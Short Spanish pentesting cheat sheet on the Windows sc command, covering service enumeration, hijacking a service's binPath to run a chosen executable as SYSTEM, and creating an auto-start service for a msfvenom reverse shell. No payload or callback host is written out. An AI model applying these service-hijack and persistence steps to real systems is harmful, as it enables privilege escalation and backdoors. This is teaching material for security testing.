# Sc — gestión de servicios en Windows

Estado, configuración y creación de servicios con sc.

## 5. Servicios: cuentas, estado y rutas débiles

Estado de los servicios:

```
sc query state= all                            # todos los servicios con su estado
sc query state= all | find "DHCP"              # filtrar por nombre (cmd)
Get-Service | Where-Object {$_.Name -like "*DHCP*"}     # filtrar en PowerShell
```

- `state= all` → todos (por defecto `sc query` solo muestra los arrancados).
- Estado `RUNNING` / `STOPPED` → en marcha o parado.

Comprobación y arreglo del atacante (si tenemos admin):

```
sc qc <servicio>              # binario, cuenta de arranque y modo de inicio
sc stop <servicio>            # pararlo antes de tocarlo
sc config <servicio> binPath= "C:\ruta\nuestra.exe"   # cambiar el binario (se ejecutará como la cuenta del servicio)
sc start <servicio>
```

- `sc qc` → muestra `SERVICE_START_NAME`: si es `LocalSystem`, al arrancar el servicio corremos como SYSTEM.
- `binPath=` lleva el **espacio después del igual**: es sintaxis obligatoria de `sc`.

## 6. Reverse shell como servicio (msfvenom)

Si lo usamos como servicio nuevo:

```
sc create <servicio> binPath= "C:\ruta\svc.exe" start= auto
sc start <servicio>
```
